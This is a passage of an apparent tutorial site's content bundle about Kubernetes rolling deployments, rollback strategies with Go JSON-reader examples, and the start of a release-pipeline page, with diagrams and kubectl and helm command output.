<p>The rollout "succeeded" in 0.8 s, and that is the problem. Every new pod was Ready the moment its container started, so the controller replaced all four in two quick waves, and the old pods died on SIGTERM instantly. For about 3 seconds nothing was listening: 153 of about 2,500 requests failed (126 <code>connection refused</code>, 25 timeouts, 2 dropped mid-response).</p>
<figure class="diagram">
<svg viewBox="0 0 780 220" role="img" aria-label="Errors per second during the two real rollouts: the naive rollout fails 22, 50, 50 and 31 requests in seconds 5 to 8; the rollout with probes and draining fails none.">
  <defs><marker id="arr-roll-3" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <path class="line" d="M80 170 H740" marker-end="url(#arr-roll-3)"/>
  <path class="line" d="M80 170 V30" marker-end="url(#arr-roll-3)"/>
  <text x="70" y="174" text-anchor="end" class="small">0</text>
  <text x="70" y="74" text-anchor="end" class="small">50</text>
  <path class="line dashed" d="M80 70 H730"/>
  <text x="40" y="24" class="small">failed requests per second (of 50)</text>
  <text x="300" y="44" class="small">naive: 153 errors</text>
  <rect class="box bad" x="230" y="126" width="30" height="44"/>
  <rect class="box bad" x="270" y="70" width="30" height="100"/>
  <rect class="box bad" x="310" y="70" width="30" height="100"/>
  <rect class="box bad" x="350" y="108" width="30" height="62"/>
  <text x="245" y="190" text-anchor="middle" class="small">5</text>
  <text x="285" y="190" text-anchor="middle" class="small">6</text>
  <text x="325" y="190" text-anchor="middle" class="small">7</text>
  <text x="365" y="190" text-anchor="middle" class="small">8</text>
  <text x="410" y="210" text-anchor="middle" class="small">seconds since the load started (set image at t = 5 s)</text>
  <path class="line ok" d="M440 168 H720"/>
  <text x="580" y="155" text-anchor="middle" class="small">with readiness + preStop + drain: 0 errors</text>
</svg>
<figcaption>Real counts from the two runs on this page; same cluster, same images, same 25%/25% strategy.</figcaption>
</figure>

<p><strong>Run 2: <code>good.yaml</code></strong> (readiness probe, preStop sleep, SIGTERM drain), same strategy:</p>
<pre><code>$ kubectl set image deploy/web web=swe-cicd-d/app:v2     # at t=05s
$ time kubectl rollout status deploy/web
deployment "web" successfully rolled out
real	0m7.533s
$ kubectl logs pod/load
…
t=06s v1=50
t=07s v1=50
t=08s v1=46 v2=4
t=09s v1=34 v2=16
t=10s v1=21 v2=29
t=11s v1=18 v2=32
t=12s v1=16 v2=34
t=13s v1=9 v2=41
t=14s v2=50
t=15s v2=50
…
total: v1=543 v2=1956</code></pre>
<p>Zero errors out of about 2,500. The rollout took 7.5 s instead of 0.8 s because the controller waited for each new pod to pass <code>/readyz</code>, and for about 6 seconds v1 and v2 answered side by side. That is the mixed-version window your API and schema must survive.</p>

<p><strong>Run 3: a release that never becomes ready.</strong> v3 is built with a readiness check that always fails (think: it can't reach a dependency). <code>progressDeadlineSeconds</code> is 60 here to keep the demo short:</p>
<pre><code># v3 is built so that its readiness check never passes (a dependency it can't reach)
$ kubectl set image deploy/web web=swe-cicd-d/app:v3
$ time kubectl rollout status deploy/web
Waiting for deployment "web" rollout to finish: 2 out of 4 new replicas have been updated...
…
error: deployment "web" exceeded its progress deadline
real	1m0.234s

$ kubectl get pods -l app=web
NAME                   READY   STATUS    RESTARTS   AGE
web-554b68bdfc-ltpcb   1/1     Running   0          96s
web-554b68bdfc-st8hp   1/1     Running   0          100s
web-554b68bdfc-wxz9n   1/1     Running   0          99s
web-6457c4cd54-2xd75   0/1     Running   0          61s
web-6457c4cd54-hzqvc   0/1     Running   0          61s

$ kubectl get deploy web -o jsonpath='{.status.conditions[?(@.type=="Progressing")]...}'
False ProgressDeadlineExceeded: ReplicaSet "web-6457c4cd54" has timed out progressing.

$ kubectl rollout undo deploy/web
deployment.apps/web rolled back
$ time kubectl rollout status deploy/web
deployment "web" successfully rolled out
real	0m3.818s

$ kubectl get rs                # some columns removed
NAME             DESIRED   CURRENT   READY   IMAGES
web-554b68bdfc   4         4         4       swe-cicd-d/app:v2
web-6457c4cd54   0         0         0       swe-cicd-d/app:v3
web-6d78698cb8   0         0         0       swe-cicd-d/app:v1

# the load client ran through all of it: 100 s at 50 req/s
total: v2=4982</code></pre>
<p>The rollout stopped after the first wave: 2 v3 pods not Ready, 3 v2 pods still serving (capacity down to 75%, as <code>maxUnavailable</code> allows). Users saw no errors, because unready pods get no traffic. <code>rollout status</code> failed only after the deadline, and nothing rolled back until we ran <code>undo</code>, which brought back the v2 ReplicaSet in under 4 s. (<code>kubectl</code> also printed a warning that <code>undo</code> does not update the <code>last-applied-configuration</code> annotation: in a GitOps setup, revert in Git instead.)</p>

<p><strong>Real-world scenario (hypothetical).</strong> A service runs 40 pods at 70% CPU. With the defaults, a rollout removes 10 pods at once, so the remaining 30 run at about 93%, and p99 latency climbs on every deploy. Switching to <code>maxSurge: 25%</code>, <code>maxUnavailable: 0</code> keeps 40 serving pods throughout, at the cost of 10 extra pods during the rollout. Lowering <code>progressDeadlineSeconds</code> to 180 and running <code>kubectl rollout status</code> (or the Argo CD health check) in the pipeline turns a stuck rollout into a failed deploy job within 3 minutes, which triggers <code>rollout undo</code>.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>No readiness probe.</strong> The rollout finishes instantly and sends traffic to pods that can't serve yet: our run lost 6% of requests in 4 seconds. A probe that only checks "process is up" is barely better: check what the pod needs to serve.</li>
  <li><strong>No preStop / no SIGTERM handling.</strong> Endpoint removal and SIGTERM happen at the same time, so an app that exits at once drops connections still being routed to it. Add a short preStop sleep and call <code>http.Server.Shutdown</code>.</li>
  <li><strong><code>maxUnavailable</code> too high for the load.</strong> The pods that remain take the whole load. If the service runs hot, use <code>maxUnavailable: 0</code> and pay for surge capacity instead.</li>
  <li><strong>Incompatible versions mixing.</strong> v2 writes a field v1 can't parse, or v2 calls an endpoint v1 doesn't have. During the rollout (and after a rollback) both run. Keep N and N-1 compatible; use <a href="#feature-flags">feature flags</a> to turn on behaviour after the code is everywhere.</li>
  <li><strong>Drains longer than the grace period.</strong> preStop sleep + drain must fit inside <code>terminationGracePeriodSeconds</code>, or SIGKILL cuts the drain. Long-lived connections (<a href="#websockets">WebSockets</a>, streams) need a longer grace period or a client that reconnects.</li>
  <li><strong>Trusting "successfully rolled out".</strong> It means pods are Ready, not that the release works. Watch error rate and latency after the rollout, or use <a href="#canary-releases">canary releases</a> to check with a small slice first.</li>
</ul>
<div class="callout warn"><strong>Kubernetes does not roll back a failed rollout.</strong> <code>ProgressDeadlineExceeded</code> is only a status condition. If nothing in your pipeline reacts to it, the Deployment stays half-rolled, at reduced capacity, until someone notices.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Rolling = replace pods in waves bounded by <code>maxSurge</code> (rounded up) and <code>maxUnavailable</code> (rounded down); both default to 25%.</li>
  <li>Readiness probes gate every wave; preStop + a SIGTERM drain make old pods leave cleanly. Without them our rollout lost 153 requests; with them, 0.</li>
  <li>Old and new versions serve together during the rollout, so every release must be backward compatible with the previous one.</li>
  <li>A stuck rollout ends in <code>ProgressDeadlineExceeded</code>, nothing more: automate <code>rollout status</code> + <code>rollout undo</code>.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#kubernetes">Kubernetes</a> · <a href="#liveness-readiness-probes">Liveness &amp; Readiness Probes</a> · <a href="#blue-green-deployment">Blue-Green Deployment</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#database-migrations">Database Migrations</a></p>
`;
CONTENT["rollbacks"] = `
<p class="tldr"><strong>TL;DR</strong>: A rollback puts production back to the last known-good state, fast, while you work out what went wrong. Code is easy to roll back: run the previous artifact again. What the bad version <em>did</em> is not: rows it wrote, messages it sent, emails that left the building. Design releases so the previous version can still run against whatever the new one leaves behind.</p>

<h2>The problem it solves</h2>
<p>Every release is a bet that the new version is better than the old one. Tests and canaries lower the odds of losing, but some bugs only show up with real traffic, real data, or at 3 a.m. When it happens, two clocks start:</p>
<ul>
  <li><strong>The damage clock.</strong> Every minute the bad version runs, more users fail and more bad data is written. Time to restore service is one of the DORA delivery metrics for a reason (see <a href="#ci-cd">CI/CD</a>).</li>
  <li><strong>The diagnosis clock.</strong> Finding the root cause can take hours. You don't want users to wait for it.</li>
</ul>
<p>A rollback stops the first clock without waiting for the second: go back to something that worked, then debug calmly. That only works if going back is <strong>fast, practised, and safe</strong>, and "safe" is the hard part, because the world kept moving while the bad version was live.</p>

<h2>How it works</h2>
<h3>Reach for the fastest lever first</h3>
<p>"Rollback" covers several different actions. They differ by an order of magnitude in speed, so pick the fastest one that undoes the change:</p>

<figure class="diagram">
<svg viewBox="0 0 780 350" role="img" aria-label="Rollback decision. Bad release: if the change is behind a flag, turn the flag off. Otherwise, if the old version is still serving, shift traffic back. Otherwise, if the old version can read the data the new one wrote, redeploy the previous artifact and then revert the commit on main. If not, roll forward with a fix.">
  <defs><marker id="arr-rb-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box bad" x="15" y="20" width="160" height="50" rx="8"/>
  <text x="95" y="41" text-anchor="middle" class="title">Bad release</text>
  <text x="95" y="59" text-anchor="middle" class="small">alert, SLO burn, reports</text>

  <rect class="box accent" x="215" y="20" width="210" height="50" rx="8"/><text x="320" y="50" text-anchor="middle">Change behind a flag?</text>
  <rect class="box accent" x="215" y="105" width="210" height="50" rx="8"/><text x="320" y="135" text-anchor="middle">Old version still serving?</text>
  <rect class="box accent" x="215" y="190" width="210" height="56" rx="8"/>
  <text x="320" y="213" text-anchor="middle">Can the old version read</text><text x="320" y="232" text-anchor="middle">what the new one wrote?</text>

  <rect class="box ok" x="500" y="20" width="265" height="50" rx="8"/>
  <text x="632" y="41" text-anchor="middle" class="title">Turn the flag off</text><text x="632" y="59" text-anchor="middle" class="small">seconds, no deploy</text>
  <rect class="box ok" x="500" y="105" width="265" height="50" rx="8"/>
  <text x="632" y="126" text-anchor="middle" class="title">Shift traffic back</text><text x="632" y="144" text-anchor="middle" class="small">blue-green switch, canary weight to 0</text>
  <rect class="box ok" x="500" y="193" width="265" height="50" rx="8"/>
  <text x="632" y="214" text-anchor="middle" class="title">Redeploy previous artifact</text><text x="632" y="232" text-anchor="middle" class="small">rollout undo, helm rollback: minutes</text>
  <rect class="box" x="500" y="285" width="265" height="50" rx="8"/>
  <text x="632" y="306" text-anchor="middle" class="title">Revert the commit on main</text><text x="632" y="324" text-anchor="middle" class="small">so the next deploy doesn't re-ship it</text>
  <rect class="box bad" x="215" y="285" width="210" height="50" rx="8"/>
  <text x="320" y="306" text-anchor="middle" class="title">Roll forward</text><text x="320" y="324" text-anchor="middle" class="small">ship a fix; no clean way back</text>

  <path class="line" d="M175 45 H213" marker-end="url(#arr-rb-1)"/>
  <path class="line ok" d="M425 45 H498" marker-end="url(#arr-rb-1)"/><text x="461" y="37" text-anchor="middle" class="small">yes</text>
  <path class="line" d="M320 70 V103" marker-end="url(#arr-rb-1)"/><text x="327" y="91" class="small">no</text>
  <path class="line ok" d="M425 130 H498" marker-end="url(#arr-rb-1)"/><text x="461" y="122" text-anchor="middle" class="small">yes</text>
  <path class="line" d="M320 155 V188" marker-end="url(#arr-rb-1)"/><text x="327" y="176" class="small">no</text>
  <path class="line ok" d="M425 218 H498" marker-end="url(#arr-rb-1)"/><text x="461" y="210" text-anchor="middle" class="small">yes</text>
  <path class="line bad" d="M320 246 V283" marker-end="url(#arr-rb-1)"/><text x="327" y="268" class="small">no</text>
  <path class="line" d="M632 243 V283" marker-end="url(#arr-rb-1)"/><text x="639" y="268" class="small">then</text>
</svg>
<figcaption>The top levers are fastest because nothing is built or started: the old code is already running or already loaded. The third question is the one people forget, and it decides whether going back is safe at all.</figcaption>
</figure>

<table>
  <tr><th>Technique</th><th>Typical speed</th><th>What it fixes</th><th>What it can't fix</th></tr>
  <tr><td>Flag off (<a href="#feature-flags">Feature Flags</a>)</td><td>seconds</td><td>new behaviour that was behind the flag</td><td>bugs outside the flag; data already written by the flagged path</td></tr>
  <tr><td>Traffic shift (<a href="#blue-green-deployment">blue-green</a>, <a href="#canary-releases">canary</a>)</td><td>seconds to a minute</td><td>everything in the new build, while the old one is still running</td><td>shared state: the database, queues and caches both versions use</td></tr>
  <tr><td>Redeploy previous artifact</td><td>minutes (image pull, start-up, readiness, rollout)</td><td>code and the pod template; with Helm, the release's manifests</td><td>data, schema, external side effects; config edited outside the release</td></tr>
  <tr><td>Revert commit + pipeline</td><td>tens of minutes (full CI run)</td><td>makes <code>main</code> match production again</td><td>too slow as the first response; may conflict with later commits</td></tr>
  <tr><td>Roll forward (fix and deploy)</td><td>as long as the diagnosis takes, plus the pipeline</td><td>anything, including problems a rollback can't undo</td><td>pressure: a rushed fix can cause a second incident</td></tr>
  <tr><td>Data repair / restore from <a href="#backups">backup</a></td><td>hours</td><td>corrupted or lost data</td><td>restoring to a point in time also discards good writes made since</td></tr>
</table>

<h3>Redeploying the previous version</h3>
<p>On Kubernetes, every change to a Deployment's pod template creates a new ReplicaSet, and the old ones are kept, scaled to zero, as revision history (<code>revisionHistoryLimit</code>, default 10). Rolling back scales an old ReplicaSet back up, using the normal rolling-update machinery (see <a href="#rolling-deployments">Rolling Deployments</a>). Helm keeps a history of releases the same way (<code>--history-max</code>, default 10; see <a href="#helm-charts">Helm Charts</a>):</p>
<pre><code># Kubernetes: see the revisions, go back one, or to a specific one
kubectl rollout history deployment/orders
kubectl rollout undo deployment/orders
kubectl rollout undo deployment/orders --to-revision=41
kubectl rollout status deployment/orders --timeout=5m

# Helm: the whole release (Deployment, Service, ConfigMaps in the chart)
helm history orders
helm rollback orders            # no revision (or 0) = the previous release
helm rollback orders 41 --wait</code></pre>
<p>Two details from the Kubernetes docs matter here. First, a revision is created only when <code>.spec.template</code> changes, and rolling back restores <strong>only the pod template</strong>. A ConfigMap or Secret edited in place is not part of the revision, so it stays at its new value. Put a version in config names (<code>app-config-v7</code>) or ship config inside the Helm release so it rolls back with the code. Second, setting <code>revisionHistoryLimit: 0</code> means a rollout can't be undone at all.</p>
<p>With GitOps (Argo CD, Flux; see <a href="#real-world-infrastructure-stack">Real-World Infrastructure Stack</a>), the rollback is a <code>git revert</code> of the commit that bumped the image tag, and the controller syncs it. A manual <code>kubectl rollout undo</code> leaves the cluster out of sync with Git, and a controller with self-heal turned on will undo your rollback.</p>
<p>Whatever the tool, <strong>keep the old artifacts</strong>. Deploy images by digest, and make sure registry retention policies don't delete the last N releases. A rollback to an image that has been garbage-collected fails at the worst moment.</p>

<h3>What can't be rolled back</h3>
<p>The new version ran for a while. Everything it did outside its own process stays done when you replace it:</p>
<ul>
  <li><strong>Schema changes.</strong> A dropped or renamed column is gone for the old code too. A "down" migration that re-adds a column can't bring back the data.</li>
  <li><strong>Data written in a new format.</strong> Rows, documents, cache entries, files in object storage. The old code reads them and fails, or worse, misreads them.</li>
  <li><strong>Messages already sent.</strong> Events on a queue, webhooks, calls to other services. Consumers have processed them; some may have stored the new format themselves.</li>
  <li><strong>The outside world.</strong> Emails and push notifications sent, cards charged, orders placed with a partner. Undoing these is a business process (refunds, apologies), not a deploy.</li>
</ul>

<figure class="diagram">
<svg viewBox="0 0 780 300" role="img" aria-label="Timeline. At 10:00 v2 is deployed. In the breaking lane, v2 writes amount as an object; at 10:20 a bug is found and v1 is redeployed; v1 cannot read the rows v2 wrote. In the expand lane, v2 adds a currency field and keeps amount; after the rollback v1 reads every row.">
  <defs><marker id="arr-rb-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <path class="line" d="M110 40 H760" marker-end="url(#arr-rb-2)"/>
  <path class="line" d="M110 34 V46 M350 34 V46 M470 34 V46"/>
  <text x="110" y="24" text-anchor="middle" class="small">10:00 deploy v2</text>
  <text x="350" y="24" text-anchor="middle" class="small">10:20 bug found</text>
  <text x="480" y="24" class="small">10:22 v1 is back</text>

  <text x="55" y="105" text-anchor="middle" class="title">Breaking</text>
  <text x="55" y="123" text-anchor="middle" class="small">change</text>
  <rect class="box accent" x="110" y="78" width="230" height="58" rx="8"/>
  <text x="225" y="101" text-anchor="middle">v2 writes the new shape</text>
  <text x="225" y="121" text-anchor="middle" class="small">"amount": {"cents":1250, ...}</text>
  <rect class="box" x="350" y="78" width="110" height="58" rx="8"/><text x="405" y="112" text-anchor="middle">rollback</text>
  <rect class="box bad" x="470" y="78" width="295" height="58" rx="8"/>
  <text x="617" y="101" text-anchor="middle">v1 can't read the rows v2 wrote</text>
  <text x="617" y="121" text-anchor="middle" class="small">cannot unmarshal object into ... int64</text>
  <path class="line" d="M340 107 H348" marker-end="url(#arr-rb-2)"/>
  <path class="line bad" d="M460 107 H468" marker-end="url(#arr-rb-2)"/>

  <text x="55" y="195" text-anchor="middle" class="title">Expand</text>
  <text x="55" y="213" text-anchor="middle" class="small">only add</text>
  <rect class="box accent" x="110" y="168" width="230" height="58" rx="8"/>
  <text x="225" y="191" text-anchor="middle">v2 keeps "amount" as is</text>
  <text x="225" y="211" text-anchor="middle" class="small">and adds "currency": "EUR"</text>
  <rect class="box" x="350" y="168" width="110" height="58" rx="8"/><text x="405" y="202" text-anchor="middle">rollback</text>
  <rect class="box ok" x="470" y="168" width="295" height="58" rx="8"/>
  <text x="617" y="191" text-anchor="middle">v1 reads every row</text>
  <text x="617" y="211" text-anchor="middle" class="small">tolerant reader ignores "currency"</text>
  <path class="line" d="M340 197 H348" marker-end="url(#arr-rb-2)"/>
  <path class="line ok" d="M460 197 H468" marker-end="url(#arr-rb-2)"/>

  <text x="437" y="270" text-anchor="middle" class="small">The data written during the bad window outlives the code that wrote it.</text>
  <text x="437" y="288" text-anchor="middle" class="small">Whether the rollback is safe was decided at 10:00, by the shape of what v2 writes.</text>
</svg>
<figcaption>The same incident, two outcomes. The rollback itself is identical; only the data format v2 chose differs. The error text is the real one from the Go example below.</figcaption>
</figure>

<h3>Designing changes that can be rolled back</h3>
<ul>
  <li><strong>Expand / contract (parallel change).</strong> Described by Danilo Sato on martinfowler.com (2014) as three phases: <em>expand</em> (add the new form next to the old one), <em>migrate</em> (move readers and writers over), <em>contract</em> (remove the old form). Ship each phase as its own release. Between releases N and N+1, both versions work with the data, so rolling back one step is always safe. Applied to a column rename: add the new column and write both; backfill; switch reads; stop writing the old column; drop it a release later (see <a href="#database-migrations">Database Migrations</a>).</li>
  <li><strong>Tolerant readers.</strong> Readers ignore fields they don't know, instead of rejecting the record. Go's <code>encoding/json</code> does this by default; <code>DisallowUnknownFields</code> turns it off. If old code also <em>writes back</em> what it read, it must keep the unknown fields, or it silently deletes the new version's data (shown in the example).</li>
  <li><strong>Versioned payloads.</strong> Put a schema version in stored documents and messages (<code>"v": 2</code>), and make readers handle "a version newer than I know" explicitly: skip it, park it in a dead-letter queue, or fail loudly, rather than misread it (see <a href="#schema-versioning">Schema Versioning</a>, <a href="#api-versioning">API Versioning</a>).</li>
  <li><strong>Keep side effects behind flags.</strong> Turn on "send the new email" or "publish the new event type" with a flag after the code has been stable for a while, so a code rollback in the first hours doesn't have to deal with them.</li>
</ul>

<h2>Example</h2>
<p><strong>A rollback that fails on data, and the fix.</strong> v1 stores an order as <code>{"id": …, "amount": 1250}</code> (cents). The first attempt at v2 makes <code>amount</code> an object with a currency. The second attempt only adds a field. The readers are what v1 might use: <code>StrictV1</code> (<code>DisallowUnknownFields</code>), <code>TolerantV1</code> (plain <code>json.Unmarshal</code>), and <code>KeepingV1</code>, a tolerant reader that also keeps the fields it doesn't understand:</p>
<pre><code>package orders

import (
	"bytes"
	"encoding/json"
)

// v1: the version we may have to roll back to. Amount is in cents.
type OrderV1 struct {
	ID     string &#96;json:"id"&#96;
	Amount int64  &#96;json:"amount"&#96;
}

// v2, breaking: amount became an object. v1 cannot read this.
type OrderV2Breaking struct {
	ID     string &#96;json:"id"&#96;
	Amount struct {
		Cents    int64  &#96;json:"cents"&#96;
		Currency string &#96;json:"currency"&#96;
	} &#96;json:"amount"&#96;
}

// v2, expand step: keep "amount" with the same meaning, only add fields.
type OrderV2 struct {
	ID       string &#96;json:"id"&#96;
	Amount   int64  &#96;json:"amount"&#96;
	Currency string &#96;json:"currency"&#96;
}

// StrictV1 rejects anything it does not know. Safe-looking, rollback-hostile.
func StrictV1(b []byte) (OrderV1, error) {
	var o OrderV1
	d := json.NewDecoder(bytes.NewReader(b))
	d.DisallowUnknownFields()
	return o, d.Decode(&amp;o)
}

// TolerantV1 is encoding/json's default: unknown fields are ignored.
func TolerantV1(b []byte) (OrderV1, error) {
	var o OrderV1
	return o, json.Unmarshal(b, &amp;o)
}

// KeepingV1 is a tolerant reader that also keeps what it does not
// understand, so a v1 read-modify-write does not delete v2's data.
type KeepingV1 struct {
	OrderV1
	rest map[string]json.RawMessage
}

func (o *KeepingV1) UnmarshalJSON(b []byte) error {
	if err := json.Unmarshal(b, &amp;o.rest); err != nil {
		return err
	}
	if err := json.Unmarshal(b, &amp;o.OrderV1); err != nil {
		return err
	}
	delete(o.rest, "id")
	delete(o.rest, "amount")
	return nil
}

func (o KeepingV1) MarshalJSON() ([]byte, error) {
	m := map[string]any{"id": o.ID, "amount": o.Amount}
	for k, v := range o.rest {
		m[k] = v
	}
	return json.Marshal(m)
}

func mustJSON(v any) string {
	b, err := json.Marshal(v)
	if err != nil {
		panic(err)
	}
	return string(b)
}</code></pre>
<pre><code>func Example() {
	// 10:00 v2 (breaking) is live and writes the new format.
	var bad OrderV2Breaking
	bad.ID, bad.Amount.Cents, bad.Amount.Currency = "o-1", 1250, "EUR"
	row := mustJSON(bad)
	fmt.Println("v2 wrote:  ", row)

	// 10:20 rollback to v1. The row is still there.
	_, err := TolerantV1([]byte(row))
	fmt.Println("v1 reads:  ", err)

	// Fix: v2 only adds fields (expand). Old meaning of "amount" is kept.
	row = mustJSON(OrderV2{ID: "o-2", Amount: 1250, Currency: "EUR"})
	fmt.Println("v2 writes: ", row)

	_, err = StrictV1([]byte(row))
	fmt.Println("strict v1: ", err)

	o, err := TolerantV1([]byte(row))
	fmt.Printf("tolerant:   %+v err=%v&#92;n", o, err)

	// v1 updates the order and saves it: the currency silently disappears.
	o.Amount = 1500
	fmt.Println("v1 saves:  ", mustJSON(o))

	var k KeepingV1
	if err := json.Unmarshal([]byte(row), &amp;k); err != nil {
		panic(err)
	}
	k.Amount = 1500
	fmt.Println("keeping v1:", mustJSON(k))
}</code></pre>
<p>Real output from <code>go test</code> (Go 1.27.1), pinned in the example:</p>
<pre><code>v2 wrote:   {"id":"o-1","amount":{"cents":1250,"currency":"EUR"}}
v1 reads:   json: cannot unmarshal object into Go struct field OrderV1.amount of type int64
v2 writes:  {"id":"o-2","amount":1250,"currency":"EUR"}
strict v1:  json: unknown field "currency"
tolerant:   {ID:o-2 Amount:1250} err=&lt;nil&gt;
v1 saves:   {"id":"o-2","amount":1500}
keeping v1: {"amount":1500,"currency":"EUR","id":"o-2"}</code></pre>
<p>Line by line: the breaking v2 makes the rollback fail on every row it wrote. The expand-only v2 still breaks a <strong>strict</strong> reader, so "reject unknown fields" is a rollback hazard even for purely additive changes. The tolerant reader works, but when v1 saves the order back, <code>currency</code> is gone: a silent data loss that no error reports. <code>KeepingV1</code> carries unknown fields through a read-modify-write, so v2's data survives the time v1 is back in charge.</p>

<p><strong>Real-world scenario (hypothetical numbers).</strong> An order service handles 50 writes a second. v2 ships at 10:00 and changes the stored <code>amount</code> to an object. At 10:20 a pricing bug is found and on-call runs <code>kubectl rollout undo</code>; v1 is back by 10:22. In those 22 minutes v2 wrote about 66,000 orders (50 × 1,320 s). v1 now fails on every one of them: order pages, refunds and the nightly export all break, and the incident is bigger after the rollback than before it. The options are a hurried v1.1 that can read both shapes (a roll forward), or a data migration back to the old shape. With the expand-only v2, the same rollback finishes at 10:22 and the incident is over.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>A rollback nobody has tested.</strong> If the first time you run <code>helm rollback</code> is during an outage, you find out then that the old image was garbage-collected, the old chart doesn't render with today's values, or the old version can't read today's data. Rehearse: in staging, deploy N+1, roll back to N, run the smoke tests, as part of the release process.</li>
  <li><strong>Rolling back without knowing what changed.</strong> In the Knight Capital incident (1 August 2012), new code had reached only seven of eight servers. According to the SEC's order, while trying to stop the problem the team uninstalled the new code from the seven correct servers, which made things worse: incoming orders then triggered the old defective code on those servers too. Before rolling back, know what is running where.</li>
  <li><strong>Migrations without a way back.</strong> A release that runs <code>DROP COLUMN</code> can't be rolled back by any deploy. Run destructive steps in a later release, after the new code has proven itself. A "down" migration is not a plan for data: it restores the shape, not the contents.</li>
  <li><strong>Rolling forward under pressure.</strong> "It's a one-line fix, let's just ship it" skips the safety of a known-good state. A rushed fix can easily cause a second incident. Roll back first when you can; roll forward deliberately when you must.</li>
  <li><strong>Unversioned config and flags.</strong> Changes made in a console, a ConfigMap edited in place, or a flag flip don't roll back with the code, and often don't show up in the deploy history. Keep config in Git or in the release, and record flag changes.</li>
  <li><strong>Forgetting the revert.</strong> After rolling back production, <code>main</code> still contains the bad commit, and the next unrelated deploy ships it again. Revert it, or block the pipeline, straight after the rollback.</li>
  <li><strong>Manual triggers only.</strong> A human noticing a graph adds minutes. Let canary analysis or SLO burn-rate alerts trigger the rollback automatically (see <a href="#canary-releases">Canary Releases</a>, <a href="#error-budgets">Error Budgets</a>), and keep a one-command manual path.</li>
</ul>

<div class="callout warn"><strong>Ask "can N-1 run against what N writes?" before every release, not during the incident.</strong> If the answer is no, split the change (expand now, contract later) or put the new writes behind a flag. Otherwise your rollback plan only exists on paper.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Use the fastest lever that undoes the change: flag off, traffic shift, redeploy the previous artifact, then revert the commit.</li>
  <li>Code rolls back; data, schema, messages and side effects don't. A rollback is only safe if the previous version can handle what the new one wrote.</li>
  <li>Make that true by design: expand/contract releases, tolerant readers that keep unknown fields, versioned payloads.</li>
  <li>Keep old artifacts, version your config, rehearse rollbacks, and automate the trigger.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#database-migrations">Database Migrations</a> · <a href="#schema-versioning">Schema Versioning</a> · <a href="#feature-flags">Feature Flags</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#helm-charts">Helm Charts</a> · <a href="#real-world-release-pipeline">Real-World Release Pipeline</a></p>
`;
CONTENT["real-world-release-pipeline"] = `
<p class="tldr"><strong>TL;DR</strong>: A release pipeline is a chain of gates, and each gate answers one risk with one cheap way back. Commit small changes to trunk, let fast cached CI prove them, cut a SemVer tag, build the image <em>once</em> and ship it by digest, prove it in staging, let a canary prove it on a slice of real traffic, then let a feature flag release the new behaviour to users. Think of airport security: several independent checks, each catching what the one before can't see, and each able to stop a single passenger without closing the airport.</p>

<h2>The problem it solves</h2>
<p>The nine pages before this one each solve one piece. <a href="#ci-cd">CI/CD</a> automates the path, <a href="#build-caching">build caching</a> keeps it fast, <a href="#dependency-hell">Dependency Hell</a> and <a href="#semantic-versioning">Semantic Versioning</a> keep inputs and outputs under control, and <a href="#rolling-deployments">rolling</a>, <a href="#blue-green-deployment">blue-green</a>, <a href="#canary-releases">canary</a>, <a href="#feature-flags">feature flags</a> and <a href="#rollbacks">rollbacks</a> control how a change reaches users. Alone, each one leaves a gap:</p>
<ul>
  <li>Tests pass, but a dependency bump fails on production data the tests never saw.</li>
  <li>Staging passed, but production runs an image that was rebuilt, so it is not the binary staging tested.</li>
  <li>The canary looked fine at 1%, because 1% of ten minutes was 20 requests.</li>
  <li>A canary and a flag change went out together; errors rose, and nobody knows which one to undo.</li>
  <li>The deploy is automated, the rollback is a wiki page nobody has run.</li>
</ul>
<p>This page follows one Go service from commit to 100% of users, with a rollback lever at every step. The Example runs the canary and flag part for real against two local backends.</p>

<h2>How it works: the pipeline</h2>
<figure class="diagram">
<svg viewBox="0 0 780 340" role="img" aria-label="Release pipeline as a snake: trunk commit, CI, version tag, image built once; then staging, canary steps, 100 percent, feature flag ramp. Under every stage, its rollback lever. A metrics and SLO band underneath drives the canary and flag ramp decisions.">
  <defs><marker id="arr-rwrp-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box" x="20" y="30" width="164" height="56" rx="8"/>
  <text x="102" y="53" text-anchor="middle" class="title">Trunk commit</text>
  <text x="102" y="71" text-anchor="middle" class="small">small PR, reviewed</text>
  <text x="102" y="104" text-anchor="middle" class="small">↩ git revert on main</text>
  <rect class="box accent" x="212" y="30" width="164" height="56" rx="8"/>
  <text x="294" y="53" text-anchor="middle" class="title">CI</text>
  <text x="294" y="71" text-anchor="middle" class="small">vet, test -race, caches</text>
  <text x="294" y="104" text-anchor="middle" class="small">↩ red build never ships</text>
  <rect class="box" x="404" y="30" width="164" height="56" rx="8"/>
  <text x="486" y="53" text-anchor="middle" class="title">Version tag</text>
  <text x="486" y="71" text-anchor="middle" class="small">v1.8.2 (SemVer)</text>
  <text x="486" y="104" text-anchor="middle" class="small">↩ never re-tag: cut v1.8.3</text>
  <rect class="box" x="596" y="30" width="164" height="56" rx="8"/>
  <text x="678" y="53" text-anchor="middle" class="title">Image, built once</text>
  <text x="678" y="71" text-anchor="middle" class="small">app@sha256:… (digest)</text>
  <text x="678" y="104" text-anchor="middle" class="small">↩ old digests kept</text>
  <path class="line" d="M184 58 H210" marker-end="url(#arr-rwrp-1)"/>
  <path class="line" d="M376 58 H402" marker-end="url(#arr-rwrp-1)"/>
